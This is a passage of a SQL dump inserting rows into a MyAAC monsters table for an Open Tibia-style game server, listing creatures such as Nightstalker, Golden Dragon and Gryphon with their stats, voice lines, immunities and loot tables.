(13044, 0, 'Falcon Knight', 0, 250000, 235000, 105, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":100000},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13045, 0, 'Nightstalker', 0, 170000, 210000, 130, 0, '[\"The sunlight is so depressing.\",\"Come with me, my child.\",\"I\'ve been in the shadow under your bed last night.\",\"You never know what hides in the night.\",\"I remember your face - and I know where you sleep.\",\"Only the sweetest and cruelest dreams for you, my love.\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, '', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13046, 0, 'Rotten Golem', 0, 950000, 700000, 215, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"25\"}]', NULL),
(13047, 0, 'Spirit of Purity', 0, 500000, 450000, 215, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"25\"}]', NULL),
(13048, 0, 'Kroazur', 0, 730000, 500000, 215, 0, '[\"Chrr.\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"11261\",\"count\":\"1\",\"chance\":\"100\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"25\"}]', NULL),
(13049, 0, 'Destroyer', 0, 280000, 320000, 165, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"36457\",\"count\":\"1\",\"chance\":\"800\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13050, 0, 'Draken Warmaster', 0, 750000, 500000, 215, 0, '[\"Attack aggrezzively! Dezztroy zze intruderzz!\",\"Hizzzzz!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"12637\",\"count\":\"1\",\"chance\":\"100\"},{\"id\":\"12614\",\"count\":\"1\",\"chance\":\"300\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"25\"}]', NULL),
(13051, 0, 'Black Vixen', 0, 950000, 700000, 215, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"25\"}]', NULL),
(13052, 0, 'Bragrumol', 0, 950000, 700000, 215, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"25\"}]', NULL),
(13053, 0, 'War Golem', 0, 300000, 320000, 165, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'energy', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"36205\",\"count\":\"1\",\"chance\":\"15\"},{\"id\":\"8888;2500;2472;8885;8884;3983;2495;2469;7894\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"10\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(13054, 0, 'Primeval Chieftain', 0, 950000, 7000000, 230, 1, '[]', '[\"drown\",\"lifedrain\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"85000\"},{\"id\":\"2160\",\"count\":\"90\",\"chance\":\"99000\"},{\"id\":\"7385\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"30000\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"22000\"},{\"id\":\"22397;22396;28999;46139;46137;42183\",\"count\":\"1\",\"chance\":\"25000\"},{\"id\":\"41060;36510;41298;41294;42139;41272\",\"count\":\"1\",\"chance\":\"60000\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"12000\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"10000\"},{\"id\":\"40407\",\"count\":\"5\",\"chance\":\"15000\"},{\"id\":\"41592\",\"count\":\"1\",\"chance\":\"800\"},{\"id\":\"25380\",\"count\":\"2\",\"chance\":\"100000\"},{\"id\":\"12647;40860;40951;24684;41022;40851;13529;41241;41197;40852;41046;41048;28663;27730;30692;30691;25926;25934;25942\",\"count\":\"1\",\"chance\":\"60000\"}]', NULL),
(13055, 0, 'Rorc', 0, 1100000, 1300000, 215, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"24631\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"25\"}]', NULL),
(13056, 0, 'Boogy', 0, 1500000, 2000000, 215, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"25\"}]', NULL),
(13057, 0, 'Kollos', 0, 1700000, 2000000, 215, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"25\"}]', NULL),
(13058, 0, 'Gorillion', 0, 170000000, 150000000, 340, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13059, 0, 'Spiky Carnivor', 0, 1500000, 2000000, 215, 1, '[\"Encounter the flames of destiny!\",\"Fire and destruction!\",\"I will end your torment. Do not run, little mortal.\",\"Join me, brothers, for a BLOODY FRENZY!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"25\"}]', NULL),
(13060, 0, 'Shadow Pupil', 0, 3000000, 2300000, 215, 0, '[\"When I\'m finished with you, you\'ll be a shadow of your former self.\"]', '[\"invisible\",\"drown\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"25\"}]', NULL),
(13061, 0, 'Mystiq', 0, 1500000, 12000000, 380, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"85000\"},{\"id\":\"2160\",\"count\":\"90\",\"chance\":\"99000\"},{\"id\":\"7385\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"30000\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"22000\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"12000\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"10000\"},{\"id\":\"40407\",\"count\":\"5\",\"chance\":\"15000\"},{\"id\":\"41592;41108;40905\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"41490;41489;41488\",\"count\":\"1\",\"chance\":\"2500\"},{\"id\":\"41060;36510;41298;41294;42139;41272\",\"count\":\"1\",\"chance\":\"60000\"},{\"id\":\"25380\",\"count\":\"2\",\"chance\":\"100000\"},{\"id\":\"22397;22396;28999;46139;46137;42183\",\"count\":\"1\",\"chance\":\"25000\"},{\"id\":\"12647;40860;40951;24684;41022;40851;13529;41241;41197;40852;41046;41048;28663;27730;30692;30691;25926;25934;25942\",\"count\":\"1\",\"chance\":\"100000\"}]', NULL),
(13062, 0, 'Arcanum', 0, 199000000, 180000000, 340, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13063, 0, 'Sorcelight', 0, 199000000, 180000000, 340, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13064, 0, 'Grimreaper', 0, 230000000, 250000000, 340, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(13065, 0, 'Captain Jones', 0, 20000000, 10000000, 240, 0, '[\"Yooh Ho Hooh Ho!\",\"Hell is waiting for You!\",\"It\'s alive!\",\"The curse! Aww the curse!\",\"You will not get my treasure!\"]', '[\"paralyze\",\"lifedrain\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"34068\",\"count\":\"1\",\"chance\":\"60000\"}]', NULL),
(13066, 0, 'Zarabustor', 0, 0, 22000000, 290, 0, '[]', '[\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"36416\",\"count\":\"1\",\"chance\":\"43750\"}]', NULL),
(13067, 0, 'Kingly Deer', 0, 20000000, 18000000, 490, 0, '[]', '[\"invisible\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"13539\",\"count\":\"1\",\"chance\":\"100000\"}]', NULL);
INSERT INTO `myaac_monsters` (`id`, `hidden`, `name`, `mana`, `exp`, `health`, `speed_lvl`, `use_haste`, `voices`, `immunities`, `elements`, `summonable`, `convinceable`, `pushable`, `canpushitems`, `canwalkonenergy`, `canwalkonpoison`, `canwalkonfire`, `runonhealth`, `hostile`, `attackable`, `rewardboss`, `defense`, `armor`, `canpushcreatures`, `race`, `loot`, `summons`) VALUES
(13068, 0, 'War Horse', 0, 750000, 3000000, 215, 1, '[]', '[\"invisible\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2157\",\"count\":\"5\",\"chance\":\"85000\"},{\"id\":\"2160\",\"count\":\"90\",\"chance\":\"99000\"},{\"id\":\"8888;2500;2472;8885;8884\",\"count\":1,\"chance\":\"30000\"},{\"id\":\"3983;2495;2469;7894\",\"count\":1,\"chance\":\"22000\"},{\"id\":\"5462;2644;11118;11240\",\"count\":1,\"chance\":\"12000\"},{\"id\":\"2537;2514;2499\",\"count\":1,\"chance\":\"10000\"},{\"id\":\"40407\",\"count\":\"5\",\"chance\":\"7000\"},{\"id\":\"13939\",\"count\":\"1\",\"chance\":\"800\"},{\"id\":\"22397;22396;28999;46139;46137;42183\",\"count\":\"1\",\"chance\":\"25000\"},{\"id\":\"25380\",\"count\":\"2\",\"chance\":\"100000\"},{\"id\":\"41060;36510;41298;41294;42139;41272\",\"count\":\"1\",\"chance\":\"20000\"},{\"id\":\"12647;40860;40951;24684;41022;40851;13529;41197;40852;41046;41048;28663;27730;30692;30691;25926;25934;25942\",\"count\":\"1\",\"chance\":\"40000\"}]', NULL),
(13069, 0, 'Shadowfin Overlord', 0, 80000000, 26000000, 290, 1, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"40500\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"40500\"},{\"id\":\"2148\",\"count\":\"69\",\"chance\":\"40500\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"24169\",\"count\":\"1\",\"chance\":\"3000\"}]', NULL),
(13070, 0, 'Molten Dread', 0, 20000000, 13000000, 240, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"40500\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"40500\"},{\"id\":\"2148\",\"count\":\"69\",\"chance\":\"40500\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"24169\",\"count\":\"1\",\"chance\":\"3000\"}]', NULL),
(13071, 0, 'Vile Serpent', 0, 75000000, 19000000, 290, 1, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"40500\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"40500\"},{\"id\":\"2148\",\"count\":\"69\",\"chance\":\"40500\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"24169\",\"count\":\"1\",\"chance\":\"3000\"}]', NULL),
(13072, 0, 'Seacrest Serpent', 0, 500000, 450000, 215, 0, '[\"WARAAAHAAARRRR!\",\"LOOK INTO THE LIGHT...\",\"LEAVE THESE GROUNDS...\",\"THE DARK TIDE WILL SWALLOW YOU...\"]', '[\"drown\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"24116\",\"count\":\"1\",\"chance\":\"150\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"100\"}]', NULL),
(13073, 0, 'Scaleborn', 0, 500000, 450000, 215, 0, '[]', '[\"invisible\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"100\"}]', NULL),
(13074, 0, 'Twisted Shaper', 0, 650000, 500000, 215, 0, '[\"Ti Jezz Kur Tar!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"37431;27053\",\"count\":\"1\",\"chance\":\"150\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13075, 0, 'Metal Gargoyle', 0, 790000, 600000, 215, 0, '[\"*click*\",\"*clonk*\",\"*stomp*\"]', '[\"invisible\",\"earth\",\"paralyze\",\"lifedrain\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'energy', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"23564\",\"count\":\"1\",\"chance\":\"100\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13076, 0, 'Gryphon', 0, 790000, 600000, 215, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"36521\",\"count\":\"1\",\"chance\":\"200\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(13077, 0, 'Golden Dragon', 0, 950000, 700000, 215, 0, '[\"GROOAAARRR\",\"FCHHHHH\"]', '[\"invisible\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"25\"}]', NULL),
(13078, 0, 'Elite Seacrest Serpent', 0, 500000, 450000, 215, 0, '[\"WARAAAHAAARRRR!\",\"LOOK INTO THE LIGHT...\",\"LEAVE THESE GROUNDS...\",\"THE DARK TIDE WILL SWALLOW YOU...\"]', '[\"drown\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
